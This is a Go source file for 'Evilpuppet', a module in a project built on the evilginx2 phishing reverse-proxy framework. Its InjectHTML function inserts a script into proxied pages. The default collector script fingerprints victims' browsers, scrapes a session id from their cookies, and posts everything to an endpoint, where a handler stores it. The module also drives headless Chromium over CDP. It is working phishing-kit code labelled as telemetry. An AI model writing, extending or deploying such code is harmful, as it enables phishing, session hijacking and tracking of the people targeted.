package core

import (
	"encoding/json"
	"fmt"
	"net/http"
	"strings"

	"github.com/kgretzky/evilginx2/log"
)

// Evilpuppet injects telemetry scripts and manages headless Chromium via CDP.
type Evilpuppet struct {
	cfg *EvilpuppetConfig
	cdp *PuppetCDPManager
}

func NewEvilpuppet(cfg *EvilpuppetConfig) *Evilpuppet {
	if cfg == nil {
		cfg = &EvilpuppetConfig{Headless: true, MaxBrowsers: 3, SessionTTL: 300}
	}
	if cfg.MaxBrowsers <= 0 {
		cfg.MaxBrowsers = 3
	}
	if cfg.SessionTTL <= 0 {
		cfg.SessionTTL = 300
	}
	return &Evilpuppet{
		cfg: cfg,
		cdp: NewPuppetCDPManager(cfg),
	}
}

func (e *Evilpuppet) Configure(cfg *EvilpuppetConfig) {
	if cfg == nil {
		return
	}
	e.cfg = cfg
	if cfg.MaxBrowsers <= 0 {
		cfg.MaxBrowsers = 3
	}
	if cfg.SessionTTL <= 0 {
		cfg.SessionTTL = 300
	}
	e.cdp = NewPuppetCDPManager(cfg)
}

func (e *Evilpuppet) StartCDP() error {
	if e.cdp == nil {
		return fmt.Errorf("cdp manager not initialized")
	}
	return e.cdp.Start()
}

func (e *Evilpuppet) StopCDP() {
	if e.cdp != nil {
		e.cdp.Stop()
	}
}

func (e *Evilpuppet) CDP() *PuppetCDPManager {
	return e.cdp
}

func (e *Evilpuppet) MaybeAutoStart() {
	if e.cfg != nil && e.cfg.Enabled && e.cfg.AutoStart {
		if err := e.StartCDP(); err != nil {
			log.Error("evilpuppet: auto_start failed: %v", err)
		}
	}
}

func (e *Evilpuppet) InjectHTML(body []byte) []byte {
	if e.cfg == nil || !e.cfg.Enabled {
		return body
	}
	s := string(body)
	lower := strings.ToLower(s)
	if !strings.Contains(lower, "</body>") {
		return body
	}

	var tag string
	switch {
	case e.cfg.ScriptURL != "":
		tag = fmt.Sprintf(`<script src="%s" defer></script>`, htmlEscapeAttr(e.cfg.ScriptURL))
	case e.cfg.InlineScript != "":
		tag = fmt.Sprintf("<script>%s</script>", e.cfg.InlineScript)
	default:
		tag = fmt.Sprintf("<script>%s</script>", e.defaultCollectorScript())
	}

	idx := strings.LastIndex(lower, "</body>")
	return []byte(s[:idx] + tag + s[idx:])
}

func (e *Evilpuppet) defaultCollectorScript() string {
	endpoint := "/api/v1/puppet/telemetry"
	if e.cfg != nil && e.cfg.TelemetryPath != "" {
		endpoint = e.cfg.TelemetryPath
	}
	return fmt.Sprintf(`(function(){
var ep=%q;
function send(t,p){try{fetch(ep,{method:"POST",credentials:"include",headers:{"Content-Type":"application/json"},body:JSON.stringify({event_type:t,payload:p,session_id:document.cookie.match(/([a-f0-9-]{8,})/)?RegExp.$1:""})})}catch(e){}}
send("fingerprint",{ua:navigator.userAgent,lang:navigator.language,platform:navigator.platform,screen:screen.width+"x"+screen.height,timezone:Intl.DateTimeFormat().resolvedOptions().timeZone,webdriver:navigator.webdriver===true});
document.addEventListener("visibilitychange",function(){if(document.visibilityState==="visible")send("visible",{});});
})();`, endpoint)
}

func (e *Evilpuppet) HandleTelemetry(w http.ResponseWriter, r *http.Request, db interface {
	InsertPuppetEvent(sessionID, eventType string, payload map[string]interface{}) error
}) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	var req struct {
		SessionID string                 `json:"session_id"`
		EventType string                 `json:"event_type"`
		Payload   map[string]interface{} `json:"payload"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	if req.EventType == "" {
		req.EventType = "telemetry"
	}
	if err := db.InsertPuppetEvent(req.SessionID, req.EventType, req.Payload); err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	w.Header().Set("Content-Type", "application/json")
	_, _ = w.Write([]byte(`{"ok":true}`))
}

func htmlEscapeAttr(v string) string {
	v = strings.ReplaceAll(v, "&", "&amp;")
	v = strings.ReplaceAll(v, `"`, "&quot;")
	v = strings.ReplaceAll(v, "<", "&lt;")
	return v
}
